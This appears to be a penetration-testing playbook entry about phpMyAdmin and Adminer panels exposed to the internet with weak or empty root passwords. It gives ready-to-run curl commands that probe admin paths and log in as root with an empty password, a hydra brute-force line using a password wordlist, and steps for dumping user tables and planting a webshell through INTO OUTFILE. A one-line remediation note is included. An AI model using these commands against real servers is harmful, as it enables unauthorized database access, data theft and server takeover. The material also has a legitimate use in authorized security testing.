---
title: phpMyAdmin / Adminer Exposure (Weak Credentials Direct Database Access)
cve: None (configuration flaw)
severity: critical
cvss: 9.0
product: phpMyAdmin / Adminer / BaoTa pma
versions: Any
ports: 80, 443, 888, 8080
keywords: phpmyadmin, adminer, pma, database, weak credentials, database dump
entry: /phpmyadmin/  /pma/  /adminer.php
verified: false
sources: Compiled from public sources (configuration flaw category)
---

## Fingerprint

```
GET /phpmyadmin/       → 200 login page
GET /adminer.php       → 200 single file
GET /pma/              → BaoTa built-in pma
```

## Prerequisites

- Admin tool exposed to the public internet.

## PoC

```bash
# 1) Probe paths
for p in /phpmyadmin/ /pma/ /adminer.php /db/ /mysql/; do
  echo "$p $(curl -s -o /dev/null -w '%{http_code}' "https://target$p")"
done

# 2) root empty password (common on BaoTa pma)
curl -s 'https://target/pma/index.php' -d 'pma_username=root&pma_password=&server=1' -o /tmp/pma.html
grep -qi 'logout\|服务器' /tmp/pma.html && echo "空口令进入"

# 3) Weak credentials
hydra -l root -P /usr/share/wordlists/rockyou.txt target http-post-form \
  '/phpmyadmin/index.php:pma_username=^USER^&pma_password=^PASS^&server=1:F=无法登录'
```

## Exploitation Steps

1. Probe paths first (read-only);
2. Empty password → weak credentials → BaoTa pma (BaoTa defaults root to the same as the panel account);
3. Once in the database, inspect `user/admin/member` table structures first, export a small sample as proof;
4. For RCE, use `INTO OUTFILE` to drop a webshell (confirm secure_file_priv and the web root);
5. Evidence: successful login page + table structure screenshots (redacted).

## Remediation and Mitigation

- Restrict pma/adminer to internal network only; disable remote root; apply least privilege to database accounts.

## References

- phpMyAdmin security recommendations.
